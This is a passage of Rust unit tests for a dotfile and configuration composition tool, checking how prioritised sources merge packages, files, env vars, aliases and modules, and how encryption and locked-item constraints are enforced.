        subscription: SubscriptionConfig {
            accept_recommended: true,
            ..Default::default()
        },
        allow_scripts: false,
    };

    let result = compose(&local, &[source, source_b], ConstraintMode::Enforce);
    assert!(result.is_err());
    let err = result.unwrap_err().to_string();
    assert!(err.contains("required resource"));
    assert!(err.contains("policy.yaml"));
}

#[test]
fn file_conflict_between_sources_records_resolution() {
    let local = make_local_profile();
    let source_a = CompositionInput {
        source_name: "alpha".into(),
        priority: 300,
        policy: ConfigSourcePolicy {
            recommended: PolicyItems {
                files: vec![ManagedFileSpec {
                    patch: None,
                    source: "alpha/tool.conf".into(),
                    target: "~/.config/tool.conf".into(),
                    strategy: None,
                    private: false,
                    origin: None,
                    encryption: None,
                    permissions: None,
                }],
                ..Default::default()
            },
            ..Default::default()
        },
        constraints: Default::default(),
        layers: vec![],
        subscription: SubscriptionConfig {
            accept_recommended: true,
            ..Default::default()
        },
        allow_scripts: false,
    };
    let source_b = CompositionInput {
        source_name: "beta".into(),
        priority: 700,
        policy: ConfigSourcePolicy {
            recommended: PolicyItems {
                files: vec![ManagedFileSpec {
                    patch: None,
                    source: "beta/tool.conf".into(),
                    target: "~/.config/tool.conf".into(),
                    strategy: None,
                    private: false,
                    origin: None,
                    encryption: None,
                    permissions: None,
                }],
                ..Default::default()
            },
            ..Default::default()
        },
        constraints: Default::default(),
        layers: vec![],
        subscription: SubscriptionConfig {
            accept_recommended: true,
            ..Default::default()
        },
        allow_scripts: false,
    };

    let result = compose(&local, &[source_a, source_b], ConstraintMode::Enforce).unwrap();
    // Beta wins (higher priority)
    let file = result
        .resolved
        .merged
        .files
        .managed
        .iter()
        .find(|f| f.target.to_string_lossy().contains("tool.conf"))
        .unwrap();
    assert_eq!(file.source, "beta/tool.conf");
    // Conflict recorded
    let conflict = result
        .conflicts
        .iter()
        .find(|c| c.resource_id.contains("tool.conf"));
    assert!(conflict.is_some());
    assert_eq!(conflict.unwrap().winning_source, "beta");
}

#[test]
fn equal_priority_file_conflict_is_unresolvable() {
    let local = make_local_profile();
    let source_a = CompositionInput {
        source_name: "team-a".into(),
        priority: 500,
        policy: ConfigSourcePolicy {
            recommended: PolicyItems {
                files: vec![ManagedFileSpec {
                    patch: None,
                    source: "team-a/settings.json".into(),
                    target: "~/.config/settings.json".into(),
                    strategy: None,
                    private: false,
                    origin: None,
                    encryption: None,
                    permissions: None,
                }],
                ..Default::default()
            },
            ..Default::default()
        },
        constraints: Default::default(),
        layers: vec![],
        subscription: SubscriptionConfig {
            accept_recommended: true,
            ..Default::default()
        },
        allow_scripts: false,
    };
    let source_b = CompositionInput {
        source_name: "team-b".into(),
        priority: 500,
        policy: ConfigSourcePolicy {
            recommended: PolicyItems {
                files: vec![ManagedFileSpec {
                    patch: None,
                    source: "team-b/settings.json".into(),
                    target: "~/.config/settings.json".into(),
                    strategy: None,
                    private: false,
                    origin: None,
                    encryption: None,
                    permissions: None,
                }],
                ..Default::default()
            },
            ..Default::default()
        },
        constraints: Default::default(),
        layers: vec![],
        subscription: SubscriptionConfig {
            accept_recommended: true,
            ..Default::default()
        },
        allow_scripts: false,
    };

    let result = compose(&local, &[source_a, source_b], ConstraintMode::Enforce);
    assert!(result.is_err());
    let err = result.unwrap_err().to_string();
    assert!(err.contains("conflict"));
    assert!(err.contains("settings.json"));
}

#[test]
fn required_modules_always_included() {
    let local = make_local_profile();
    let mut source = make_source_input("acme", 500);
    source.policy.required.modules = vec!["corp-vpn".into(), "corp-certs".into()];
    let result = compose(&local, &[source], ConstraintMode::Enforce).unwrap();
    assert!(
        result
            .resolved
            .merged
            .modules
            .contains(&"corp-vpn".to_string())
    );
    assert!(
        result
            .resolved
            .merged
            .modules
            .contains(&"corp-certs".to_string())
    );
}

#[test]
fn recommended_modules_included_when_accepted() {
    let local = make_local_profile();
    let mut source = make_source_input("acme", 500);
    source.policy.recommended.modules = vec!["editor".into()];
    source.subscription.accept_recommended = true;
    let result = compose(&local, &[source], ConstraintMode::Enforce).unwrap();
    assert!(
        result
            .resolved
            .merged
            .modules
            .contains(&"editor".to_string())
    );
}

#[test]
fn recommended_modules_rejected() {
    let local = make_local_profile();
    let mut source = make_source_input("acme", 500);
    source.policy.recommended.modules = vec!["editor".into()];
    source.subscription.accept_recommended = true;
    source.subscription.reject = serde_yaml::from_str("modules: [editor]").unwrap();
    let result = compose(&local, &[source], ConstraintMode::Enforce).unwrap();
    assert!(
        !result
            .resolved
            .merged
            .modules
            .contains(&"editor".to_string())
    );
    // Verify rejection is recorded in conflicts
    assert!(
        result
            .conflicts
            .iter()
            .any(|c| c.resource_id == "module:editor"
                && c.resolution_type == ResolutionType::Rejected)
    );
}

#[test]
fn module_policy_conflicts_recorded() {
    let local = make_local_profile();
    let mut source = make_source_input("acme", 500);
    source.policy.required.modules = vec!["corp-vpn".into()];
    let result = compose(&local, &[source], ConstraintMode::Enforce).unwrap();
    assert!(result.conflicts.iter().any(
        |c| c.resource_id == "module:corp-vpn" && c.resolution_type == ResolutionType::Required
    ));
}

#[test]
fn local_modules_and_source_modules_union() {
    let mut local = make_local_profile();
    local.layers[0].spec.modules = vec!["nvim".into()];
    local.merged.modules = vec!["nvim".into()];
    let mut source = make_source_input("acme", 500);
    source.policy.required.modules = vec!["corp-vpn".into()];
    let result = compose(&local, &[source], ConstraintMode::Enforce).unwrap();
    assert!(result.resolved.merged.modules.contains(&"nvim".to_string()));
    assert!(
        result
            .resolved
            .merged
            .modules
            .contains(&"corp-vpn".to_string())
    );
}

#[test]
fn tier_items_includes_modules() {
    let items = PolicyItems {
        modules: vec!["a".into(), "b".into()],
        ..Default::default()
    };
    assert_eq!(tier_items(&items).unwrap().len(), 2);
}

// --- Encryption constraint tests ---

fn make_encryption_constraint(patterns: &[&str], backend: Option<&str>) -> SourceConstraints {
    SourceConstraints {
        encryption: Some(crate::config::EncryptionConstraint {
            required_targets: patterns.iter().map(|s| s.to_string()).collect(),
            backend: backend.map(|s| s.to_string()),
            mode: None,
        }),
        ..Default::default()
    }
}

fn make_file_spec_with_encryption(target: &str, backend: Option<&str>) -> ProfileSpec {
    ProfileSpec {
        files: Some(FilesSpec {
            managed: vec![ManagedFileSpec {
                patch: None,
                source: "source/file".into(),
                target: target.into(),
                strategy: None,
                private: false,
                origin: None,
                encryption: backend.map(|b| crate::config::EncryptionSpec {
                    backend: b.to_string(),
                    mode: crate::config::EncryptionMode::InRepo,
                }),
                permissions: None,
            }],
            ..Default::default()
        }),
        ..Default::default()
    }
}

#[test]
fn encryption_required_target_without_encryption_is_error() {
    let constraints = make_encryption_constraint(&["~/.ssh/*"], None);
    let spec = make_file_spec_with_encryption("~/.ssh/id_rsa", None);
    let mut result = collect_constraint_violations("corp", &constraints, &spec, false);
    assert!(!result.is_empty());
    let msg = result.remove(0).to_string();
    assert!(msg.contains("~/.ssh/id_rsa"), "msg: {msg}");
    assert!(msg.contains("~/.ssh/*"), "msg: {msg}");
    assert!(msg.contains("encryption"), "msg: {msg}");
}

#[test]
fn encryption_required_target_with_encryption_passes() {
    let constraints = make_encryption_constraint(&["~/.ssh/*"], None);
    let spec = make_file_spec_with_encryption("~/.ssh/id_rsa", Some("sops"));
    assert!(collect_constraint_violations("corp", &constraints, &spec, false).is_empty());
}

#[test]
fn encryption_non_matching_target_without_encryption_passes() {
    let constraints = make_encryption_constraint(&["~/.ssh/*"], None);
    // ~/.zshrc does not match ~/.ssh/* — no enforcement
    let spec = make_file_spec_with_encryption("~/.zshrc", None);
    assert!(collect_constraint_violations("corp", &constraints, &spec, false).is_empty());
}

#[test]
fn encryption_empty_required_targets_no_enforcement() {
    let constraints = SourceConstraints {
        encryption: Some(crate::config::EncryptionConstraint {
            required_targets: vec![],
            backend: Some("sops".into()),
            mode: None,
        }),
        ..Default::default()
    };
    // Even though a backend is specified, empty requiredTargets means no enforcement
    let spec = make_file_spec_with_encryption("~/.ssh/id_rsa", None);
    assert!(collect_constraint_violations("corp", &constraints, &spec, false).is_empty());
}

#[test]
fn encryption_no_constraint_field_no_enforcement() {
    let constraints = SourceConstraints::default();
    // No encryption constraint at all
    let spec = make_file_spec_with_encryption("~/.ssh/id_rsa", None);
    assert!(collect_constraint_violations("corp", &constraints, &spec, false).is_empty());
}

#[test]
fn encryption_wrong_backend_is_error() {
    let constraints = make_encryption_constraint(&["~/.aws/*"], Some("sops"));
    let spec = make_file_spec_with_encryption("~/.aws/credentials", Some("age"));
    let mut result = collect_constraint_violations("corp", &constraints, &spec, false);
    assert!(!result.is_empty());
    let msg = result.remove(0).to_string();
    assert!(msg.contains("~/.aws/credentials"), "msg: {msg}");
    assert!(msg.contains("age"), "msg: {msg}");
    assert!(msg.contains("sops"), "msg: {msg}");
}

#[test]
fn encryption_correct_backend_passes() {
    let constraints = make_encryption_constraint(&["~/.aws/*"], Some("sops"));
    let spec = make_file_spec_with_encryption("~/.aws/credentials", Some("sops"));
    assert!(collect_constraint_violations("corp", &constraints, &spec, false).is_empty());
}

#[test]
fn encryption_constraint_matches_exact_path() {
    let constraints = make_encryption_constraint(&["~/.gnupg/secring.gpg"], None);
    // Exact path match
    let spec = make_file_spec_with_encryption("~/.gnupg/secring.gpg", None);
    let mut result = collect_constraint_violations("corp", &constraints, &spec, false);
    assert!(!result.is_empty());
    assert!(
        result
            .remove(0)
            .to_string()
            .contains("~/.gnupg/secring.gpg")
    );
}

// --- Determinism: full merged output comparison ---

#[test]
fn compose_is_deterministic_full_output() {
    let local = make_local_profile();
    let input1 = make_source_input("acme", 500);
    let input2 = make_source_input("acme", 500);

    let result1 = compose(&local, &[input1], ConstraintMode::Enforce).unwrap();
    let result2 = compose(&local, &[input2], ConstraintMode::Enforce).unwrap();

    // Serialize both merged profiles and compare the full output
    let yaml1 = serde_yaml::to_string(&result1.resolved.merged).unwrap();
    let yaml2 = serde_yaml::to_string(&result2.resolved.merged).unwrap();
    assert_eq!(
        yaml1, yaml2,
        "Full merged output must be identical across runs"
    );

    // Also check conflict counts and types match
    assert_eq!(result1.conflicts.len(), result2.conflicts.len());
    for (c1, c2) in result1.conflicts.iter().zip(result2.conflicts.iter()) {
        assert_eq!(c1.resource_id, c2.resource_id);
        assert_eq!(c1.resolution_type, c2.resolution_type);
        assert_eq!(c1.winning_source, c2.winning_source);
    }
}

#[test]
fn compose_deterministic_with_multiple_sources() {
    let local = make_local_profile();
    // Run twice with same sources in same order
    let mk = || {
        vec![
            CompositionInput {
                source_name: "alpha".into(),
                priority: 300,
                policy: ConfigSourcePolicy {
                    recommended: PolicyItems {
                        packages: Some(PackagesSpec {
                            brew: Some(BrewSpec {
                                formulae: vec!["ripgrep".into(), "fd".into()],
                                ..Default::default()
                            }),
                            ..Default::default()
                        }),
                        env: vec![EnvVar {
                            name: "PAGER".into(),
                            value: "less".into(),
                            platforms: vec![],
                        }],
                        ..Default::default()
                    },
                    ..Default::default()
                },
                constraints: Default::default(),
                layers: vec![],
                subscription: SubscriptionConfig {
                    accept_recommended: true,
                    ..Default::default()
                },
                allow_scripts: false,
            },
            CompositionInput {
                source_name: "beta".into(),
                priority: 700,
                policy: ConfigSourcePolicy {
                    recommended: PolicyItems {
                        packages: Some(PackagesSpec {
                            brew: Some(BrewSpec {
                                formulae: vec!["jq".into()],
                                ..Default::default()
                            }),
                            ..Default::default()
                        }),
                        env: vec![EnvVar {
                            name: "PAGER".into(),
                            value: "bat".into(),
                            platforms: vec![],
                        }],
                        ..Default::default()
                    },
                    ..Default::default()
                },
                constraints: Default::default(),
                layers: vec![],
                subscription: SubscriptionConfig {
                    accept_recommended: true,
                    ..Default::default()
                },
                allow_scripts: false,
            },
        ]
    };

    let r1 = compose(&local, &mk(), ConstraintMode::Enforce).unwrap();
    let r2 = compose(&local, &mk(), ConstraintMode::Enforce).unwrap();
    let yaml1 = serde_yaml::to_string(&r1.resolved.merged).unwrap();
    let yaml2 = serde_yaml::to_string(&r2.resolved.merged).unwrap();
    assert_eq!(yaml1, yaml2);
}

// --- Conflict resolution: env var priority ---

#[test]
fn higher_priority_source_wins_env_var() {
    let local = ResolvedProfile {
        layers: vec![ProfileLayer {
            source: "local".into(),
            profile_name: "default".into(),
            priority: crate::config::LOCAL_LAYER_PRIORITY,
            policy: LayerPolicy::Local,
            spec: ProfileSpec::default(),
        }],
        merged: MergedProfile::default(),
    };
    let low = CompositionInput {
        source_name: "low".into(),
        priority: 200,
        policy: ConfigSourcePolicy {
            recommended: PolicyItems {
                env: vec![EnvVar {
                    name: "THEME".into(),
                    value: "solarized".into(),
                    platforms: vec![],
                }],
                ..Default::default()
            },
            ..Default::default()
        },
        constraints: Default::default(),
        layers: vec![],
        subscription: SubscriptionConfig {
            accept_recommended: true,
            ..Default::default()
        },
        allow_scripts: false,
    };
    let high = CompositionInput {
        source_name: "high".into(),
        priority: 800,
        policy: ConfigSourcePolicy {
            recommended: PolicyItems {
                env: vec![EnvVar {
                    name: "THEME".into(),
                    value: "dracula".into(),
                    platforms: vec![],
                }],
                ..Default::default()
            },
            ..Default::default()
        },
        constraints: Default::default(),
        layers: vec![],
        subscription: SubscriptionConfig {
            accept_recommended: true,
            ..Default::default()
        },
        allow_scripts: false,
    };

    let result = compose(&local, &[low, high], ConstraintMode::Enforce).unwrap();
    let theme = result
        .resolved
        .merged
        .env
        .iter()
        .find(|e| e.name == "THEME")
        .expect("THEME env var must exist");
    // Higher priority (800) source processed after lower (200), so it overwrites
    assert_eq!(theme.value, "dracula");
}

#[test]
fn local_env_wins_over_source_env_at_same_name() {
    let local = ResolvedProfile {
        layers: vec![ProfileLayer {
            source: "local".into(),
            profile_name: "default".into(),
            priority: crate::config::LOCAL_LAYER_PRIORITY,
            policy: LayerPolicy::Local,
            spec: ProfileSpec {
                env: vec![EnvVar {
                    name: "EDITOR".into(),
                    value: "nvim".into(),
                    platforms: vec![],
                }],
                ..Default::default()
            },
        }],
        merged: MergedProfile {
            env: vec![EnvVar {
                name: "EDITOR".into(),
                value: "nvim".into(),
                platforms: vec![],
            }],
            ..Default::default()
        },
    };
    let source = CompositionInput {
        source_name: "corp".into(),
        priority: 500,
        policy: ConfigSourcePolicy {
            recommended: PolicyItems {
                env: vec![EnvVar {
                    name: "EDITOR".into(),
                    value: "code --wait".into(),
                    platforms: vec![],
                }],
                ..Default::default()
            },
            ..Default::default()
        },
        constraints: Default::default(),
        layers: vec![],
        subscription: SubscriptionConfig {
            accept_recommended: true,
            ..Default::default()
        },
        allow_scripts: false,
    };

    let result = compose(&local, &[source], ConstraintMode::Enforce).unwrap();
    let editor = result
        .resolved
        .merged
        .env
        .iter()
        .find(|e| e.name == "EDITOR")
        .expect("EDITOR env var must exist");
    // Local priority 1000 > source priority 500
    assert_eq!(editor.value, "nvim");
}

// --- Conflict resolution: files with different content ---

#[test]
fn higher_priority_source_wins_file_content() {
    let local = ResolvedProfile {
        layers: vec![ProfileLayer {
            source: "local".into(),
            profile_name: "default".into(),
            priority: crate::config::LOCAL_LAYER_PRIORITY,
            policy: LayerPolicy::Local,
            spec: ProfileSpec::default(),
        }],
        merged: MergedProfile::default(),
    };
    let low = CompositionInput {
        source_name: "low-src".into(),
        priority: 200,
        policy: ConfigSourcePolicy {
            recommended: PolicyItems {
                files: vec![ManagedFileSpec {
                    patch: None,
                    source: "low/gitconfig".into(),
                    target: "~/.gitconfig".into(),
                    strategy: None,
                    private: false,
                    origin: None,
                    encryption: None,
                    permissions: None,
                }],
                ..Default::default()
            },
            ..Default::default()
        },
        constraints: Default::default(),
        layers: vec![],
        subscription: SubscriptionConfig {
            accept_recommended: true,
            ..Default::default()
        },
        allow_scripts: false,
    };
    let high = CompositionInput {
        source_name: "high-src".into(),
        priority: 800,
        policy: ConfigSourcePolicy {
            recommended: PolicyItems {
                files: vec![ManagedFileSpec {
                    patch: None,
                    source: "high/gitconfig".into(),
                    target: "~/.gitconfig".into(),
                    strategy: None,
                    private: false,
                    origin: None,
                    encryption: None,
                    permissions: None,
                }],
                ..Default::default()
            },
            ..Default::default()
        },
        constraints: Default::default(),
        layers: vec![],
        subscription: SubscriptionConfig {
            accept_recommended: true,
            ..Default::default()
        },
        allow_scripts: false,
    };

    let result = compose(&local, &[low, high], ConstraintMode::Enforce).unwrap();
    let file = result
        .resolved
        .merged
        .files
        .managed
        .iter()
        .find(|f| f.target.to_string_lossy().contains("gitconfig"))
        .expect("gitconfig file must exist in merged output");
    // Higher priority source's file content wins
    assert_eq!(file.source, "high/gitconfig");
}

// --- Merging with an empty source ---

#[test]
fn merging_with_empty_source_does_not_affect_result() {
    let local = make_local_profile();
    let result_no_sources = compose(&local, &[], ConstraintMode::Enforce).unwrap();

    let empty_source = CompositionInput {
        source_name: "empty".into(),
        priority: 500,
        policy: ConfigSourcePolicy::default(),
        constraints: Default::default(),
        layers: vec![],
        subscription: SubscriptionConfig::default(),
        allow_scripts: false,
    };
    let result_with_empty = compose(&local, &[empty_source], ConstraintMode::Enforce).unwrap();

    let yaml_without = serde_yaml::to_string(&result_no_sources.resolved.merged).unwrap();
    let yaml_with = serde_yaml::to_string(&result_with_empty.resolved.merged).unwrap();
    assert_eq!(
        yaml_without, yaml_with,
        "Empty source must not change the merged output"
    );
}

// --- Edge case: single source ---

#[test]
fn single_source_merges_correctly() {
    let local = ResolvedProfile {
        layers: vec![ProfileLayer {
            source: "local".into(),
            profile_name: "default".into(),
            priority: crate::config::LOCAL_LAYER_PRIORITY,
            policy: LayerPolicy::Local,
            spec: ProfileSpec {
                packages: Some(PackagesSpec {
                    brew: Some(BrewSpec {
                        formulae: vec!["git".into()],
                        ..Default::default()
                    }),
                    ..Default::default()
                }),
                ..Default::default()
            },
        }],
        merged: MergedProfile {
            packages: PackagesSpec {
                brew: Some(BrewSpec {
                    formulae: vec!["git".into()],
                    ..Default::default()
                }),
                ..Default::default()
            },
            ..Default::default()
        },
    };
    let source = CompositionInput {
        source_name: "tools".into(),
        priority: 500,
        policy: ConfigSourcePolicy {
            recommended: PolicyItems {
                packages: Some(PackagesSpec {
                    brew: Some(BrewSpec {
                        formulae: vec!["fzf".into()],
                        ..Default::default()
                    }),
                    ..Default::default()
                }),
                env: vec![EnvVar {
                    name: "FZF_DEFAULT_OPTS".into(),
                    value: "--height 40%".into(),
                    platforms: vec![],
                }],
                ..Default::default()
            },
            ..Default::default()
        },
        constraints: Default::default(),
        layers: vec![],
        subscription: SubscriptionConfig {
            accept_recommended: true,
            ..Default::default()
        },
        allow_scripts: false,
    };

    let result = compose(&local, &[source], ConstraintMode::Enforce).unwrap();
    let brew = result.resolved.merged.packages.brew.as_ref().unwrap();
    assert!(brew.formulae.contains(&"git".to_string()));
    assert!(brew.formulae.contains(&"fzf".to_string()));
    assert!(
        result
            .resolved
            .merged
            .env
            .iter()
            .any(|e| e.name == "FZF_DEFAULT_OPTS")
    );
}

// --- Edge case: overlapping packages across sources ---

#[test]
fn overlapping_packages_are_unioned_not_duplicated() {
    let local = ResolvedProfile {
        layers: vec![ProfileLayer {
            source: "local".into(),
            profile_name: "default".into(),
            priority: crate::config::LOCAL_LAYER_PRIORITY,
            policy: LayerPolicy::Local,
            spec: ProfileSpec {
                packages: Some(PackagesSpec {
                    brew: Some(BrewSpec {
                        formulae: vec!["git".into(), "curl".into()],
                        ..Default::default()
                    }),
                    pipx: vec!["black".into()],
                    ..Default::default()
                }),
                ..Default::default()
            },
        }],
        merged: MergedProfile {
            packages: PackagesSpec {
                brew: Some(BrewSpec {
                    formulae: vec!["git".into(), "curl".into()],
                    ..Default::default()
                }),
                pipx: vec!["black".into()],
                ..Default::default()
            },
            ..Default::default()
        },
    };
    let source_a = CompositionInput {
        source_name: "alpha".into(),
        priority: 300,
        policy: ConfigSourcePolicy {
            recommended: PolicyItems {
                packages: Some(PackagesSpec {
                    brew: Some(BrewSpec {
                        formulae: vec!["git".into(), "ripgrep".into()],
                        ..Default::default()
                    }),
                    pipx: vec!["ruff".into(), "black".into()],
                    ..Default::default()
                }),
                ..Default::default()
            },
            ..Default::default()
        },
        constraints: Default::default(),
        layers: vec![],
        subscription: SubscriptionConfig {
            accept_recommended: true,
            ..Default::default()
        },
        allow_scripts: false,
    };
    let source_b = CompositionInput {
        source_name: "beta".into(),
        priority: 700,
        policy: ConfigSourcePolicy {
            recommended: PolicyItems {
                packages: Some(PackagesSpec {
                    brew: Some(BrewSpec {
                        formulae: vec!["ripgrep".into(), "jq".into()],
                        ..Default::default()
                    }),
                    ..Default::default()
                }),
                ..Default::default()
            },
            ..Default::default()
        },
        constraints: Default::default(),
        layers: vec![],
        subscription: SubscriptionConfig {
            accept_recommended: true,
            ..Default::default()
        },
        allow_scripts: false,
    };

    let result = compose(&local, &[source_a, source_b], ConstraintMode::Enforce).unwrap();
    let brew = result.resolved.merged.packages.brew.as_ref().unwrap();

    // All unique formulae present
    assert!(brew.formulae.contains(&"git".to_string()));
    assert!(brew.formulae.contains(&"curl".to_string()));
    assert!(brew.formulae.contains(&"ripgrep".to_string()));
    assert!(brew.formulae.contains(&"jq".to_string()));

    // No duplicates: count occurrences of "git" and "ripgrep"
    assert_eq!(
        brew.formulae.iter().filter(|f| *f == "git").count(),
        1,
        "git must appear exactly once"
    );
    assert_eq!(
        brew.formulae.iter().filter(|f| *f == "ripgrep").count(),
        1,
        "ripgrep must appear exactly once"
    );

    // pipx: black should not be duplicated
    let pipx = &result.resolved.merged.packages.pipx;
    assert!(pipx.contains(&"black".to_string()));
    assert!(pipx.contains(&"ruff".to_string()));
    assert_eq!(
        pipx.iter().filter(|p| *p == "black").count(),
        1,
        "black must appear exactly once"
    );
}

// --- Edge case: source_env populated correctly ---

#[test]
fn source_env_tracks_per_source_env_vars() {
    let local = make_local_profile();
    let source = CompositionInput {
        source_name: "corp".into(),
        priority: 500,
        policy: ConfigSourcePolicy {
            recommended: PolicyItems {
                env: vec![EnvVar {
                    name: "CORP_VAR".into(),
                    value: "corp-value".into(),
                    platforms: vec![],
                }],
                ..Default::default()
            },
            ..Default::default()
        },
        constraints: Default::default(),
        layers: vec![ProfileLayer {
            source: "corp".into(),
            profile_name: "corp/base".into(),
            priority: 500,
            policy: LayerPolicy::Recommended,
            spec: ProfileSpec {
                env: vec![EnvVar {
                    name: "LAYER_VAR".into(),
                    value: "from-layer".into(),
                    platforms: vec![],
                }],
                ..Default::default()
            },
        }],
        subscription: SubscriptionConfig {
            accept_recommended: true,
            ..Default::default()
        },
        allow_scripts: false,
    };

    let result = compose(&local, &[source], ConstraintMode::Enforce).unwrap();
    let corp_env = result
        .resolved
        .merged
        .source_env
        .get("corp")
        .expect("corp env must exist");
    // source_env is built from input.layers (not policy), so it should contain LAYER_VAR
    assert!(corp_env.iter().any(|e| e.name == "LAYER_VAR"));
}

// --- Edge case: compose with empty local profile ---

#[test]
fn compose_with_empty_local_and_no_sources() {
    let local = ResolvedProfile {
        layers: vec![],
        merged: MergedProfile::default(),
    };
    let result = compose(&local, &[], ConstraintMode::Enforce).unwrap();
    assert!(result.resolved.merged.env.is_empty());
    assert!(result.resolved.merged.modules.is_empty());
    assert!(result.resolved.merged.files.managed.is_empty());
    assert!(result.conflicts.is_empty());
}

// --- Edge case: aliases with same name across priorities ---

#[test]
fn higher_priority_source_wins_alias() {
    let local = ResolvedProfile {
        layers: vec![ProfileLayer {
            source: "local".into(),
            profile_name: "default".into(),
            priority: crate::config::LOCAL_LAYER_PRIORITY,
            policy: LayerPolicy::Local,
            spec: ProfileSpec {
                aliases: vec![ShellAlias {
                    name: "ll".into(),
                    command: "ls -la".into(),
                    platforms: vec![],
                }],
                ..Default::default()
            },
        }],
        merged: MergedProfile {
            aliases: vec![ShellAlias {
                name: "ll".into(),
                command: "ls -la".into(),
                platforms: vec![],
            }],
            ..Default::default()
        },
    };
    let source = CompositionInput {
        source_name: "corp".into(),
        priority: 500,
        policy: ConfigSourcePolicy {
            recommended: PolicyItems {
                aliases: vec![ShellAlias {
                    name: "ll".into(),
                    command: "exa -la".into(),
                    platforms: vec![],
                }],
                ..Default::default()
            },
            ..Default::default()
        },
        constraints: Default::default(),
        layers: vec![],
        subscription: SubscriptionConfig {
            accept_recommended: true,
            ..Default::default()
        },
        allow_scripts: false,
    };

    let result = compose(&local, &[source], ConstraintMode::Enforce).unwrap();
    let ll = result
        .resolved
        .merged
        .aliases
        .iter()
        .find(|a| a.name == "ll")
        .expect("ll alias must exist");
    // Local (priority 1000) processed after source (500), so local wins
    assert_eq!(ll.command, "ls -la");
}

// --- Additional coverage tests ---

#[test]
fn has_content_all_empty() {
    let items = PolicyItems::default();
    assert!(!has_content(&items));
}

#[test]
fn has_content_with_packages() {
    let items = PolicyItems {
        packages: Some(PackagesSpec::default()),
        ..Default::default()
    };
    assert!(has_content(&items));
}

#[test]
fn has_content_with_env() {
    let items = PolicyItems {
        env: vec![EnvVar {
            name: "A".into(),
            value: "1".into(),
            platforms: vec![],
        }],
        ..Default::default()
    };
    assert!(has_content(&items));
}

#[test]
fn has_content_with_aliases() {
    let items = PolicyItems {
        aliases: vec![ShellAlias {
            name: "g".into(),
            command: "git".into(),
            platforms: vec![],
        }],
        ..Default::default()
    };
    assert!(has_content(&items));
}

#[test]
fn has_content_with_secrets() {
    let items = PolicyItems {
        secrets: vec![crate::config::SecretSpec {
            source: "vault://test".into(),
            target: None,
            template: None,
            backend: None,
            envs: None,
        }],
        ..Default::default()
    };
    assert!(has_content(&items));
}

#[test]
fn has_content_with_system() {
    let items = PolicyItems {
        system: std::collections::BTreeMap::from([(
            "shell".into(),
            serde_yaml::Value::String("/bin/zsh".into()),
        )]),
        ..Default::default()
    };
    assert!(has_content(&items));
}

#[test]
fn has_content_with_profiles() {
    let items = PolicyItems {
        profiles: vec!["base".into()],
        ..Default::default()
    };
    assert!(has_content(&items));
}

#[test]
fn policy_items_to_spec_converts_all_fields() {
    let items = PolicyItems {
        packages: Some(PackagesSpec {
            brew: Some(BrewSpec {
                formulae: vec!["git".into()],
                ..Default::default()
            }),
            ..Default::default()
        }),
        files: vec![ManagedFileSpec {
            patch: None,
            source: "f.yaml".into(),
            target: "~/.config/f.yaml".into(),
            strategy: None,
            private: false,
            origin: None,
            encryption: None,
            permissions: None,
        }],
        env: vec![EnvVar {
            name: "A".into(),
            value: "1".into(),
            platforms: vec![],
        }],
        aliases: vec![ShellAlias {
            name: "g".into(),
            command: "git".into(),
            platforms: vec![],
        }],
        modules: vec!["nvim".into()],
        secrets: vec![crate::config::SecretSpec {
            source: "vault://test".into(),
            target: None,
            template: None,
            backend: None,
            envs: None,
        }],
        ..Default::default()
    };

    let spec = policy_items_to_spec(&items);
    assert!(spec.packages.is_some());
    assert!(spec.files.is_some());
    assert_eq!(spec.files.unwrap().managed.len(), 1);
    assert_eq!(spec.env.len(), 1);
    assert_eq!(spec.aliases.len(), 1);
    assert_eq!(spec.modules.len(), 1);
    assert_eq!(spec.secrets.len(), 1);
}

#[test]
fn policy_items_to_spec_empty_files_means_no_files_spec() {
    let items = PolicyItems {
        files: vec![],
        ..Default::default()
    };
    let spec = policy_items_to_spec(&items);
    assert!(spec.files.is_none());
}

#[test]
fn check_locked_violations_no_conflict() {
    let locked = PolicyItems::default();
    let merged = MergedProfile::default();
    assert!(check_locked_violations("src", &locked, &merged).is_ok());
}

#[test]
fn check_locked_violations_detects_override() {
    let locked = PolicyItems {
        files: vec![ManagedFileSpec {
            patch: None,
            source: "corp/policy.yaml".into(),
            target: "~/.config/policy.yaml".into(),
            strategy: None,
            private: false,
            origin: None,
            encryption: None,
            permissions: None,
        }],
        ..Default::default()
    };
    let mut merged = MergedProfile::default();
    merged.files.managed.push(ManagedFileSpec {
        patch: None,
        source: "local/override.yaml".into(), // different source
        target: "~/.config/policy.yaml".into(), // same target
        strategy: None,
        private: false,
        origin: None,
        encryption: None,
        permissions: None,
    });
    let result = check_locked_violations("corp", &locked, &merged);
    assert!(result.is_err());
    let err = result.unwrap_err().to_string();
    assert!(err.contains("locked"));
    assert!(err.contains("policy.yaml"));
}

#[test]
fn check_locked_violations_same_source_is_ok() {
    let locked = PolicyItems {
        files: vec![ManagedFileSpec {
            patch: None,
            source: "corp/policy.yaml".into(),
            target: "~/.config/policy.yaml".into(),
            strategy: None,
            private: false,
            origin: None,
            encryption: None,
            permissions: None,
        }],
        ..Default::default()
    };
    let mut merged = MergedProfile::default();
    merged.files.managed.push(ManagedFileSpec {
        patch: None,
        source: "corp/policy.yaml".into(), // same source
        target: "~/.config/policy.yaml".into(),
        strategy: None,
        private: false,
        origin: None,
        encryption: None,
        permissions: None,
    });
    assert!(check_locked_violations("corp", &locked, &merged).is_ok());
}

#[test]
fn detect_permission_changes_new_source() {
    let old: Vec<CompositionInput> = vec![];
    let new = vec![CompositionInput {
        source_name: "new-src".into(),
        priority: 500,
        policy: ConfigSourcePolicy::default(),
        constraints: Default::default(),
        layers: vec![],
        subscription: SubscriptionConfig::default(),
        allow_scripts: false,
    }];
    let changes = detect_permission_changes(&old, &new);
    assert_eq!(changes.len(), 1);
    assert_eq!(changes[0].source, "new-src");
    assert!(changes[0].description.contains("New source"));
}

#[test]
fn detect_permission_changes_locked_items_increased() {
    let old = vec![CompositionInput {
        source_name: "corp".into(),
        priority: 500,
        policy: ConfigSourcePolicy {
            locked: PolicyItems::default(), // 0 locked items
            ..Default::default()
        },
        constraints: Default::default(),
        layers: vec![],
        subscription: SubscriptionConfig::default(),
        allow_scripts: false,
    }];
    let new = vec![CompositionInput {
        source_name: "corp".into(),
        priority: 500,
        policy: ConfigSourcePolicy {
            locked: PolicyItems {
                files: vec![ManagedFileSpec {
                    patch: None,
                    source: "new-lock.yaml".into(),
                    target: "~/.lock".into(),
                    strategy: None,
                    private: false,
                    origin: None,
                    encryption: None,
                    permissions: None,
                }],
                ..Default::default()
            },
            ..Default::default()
        },
        constraints: Default::default(),
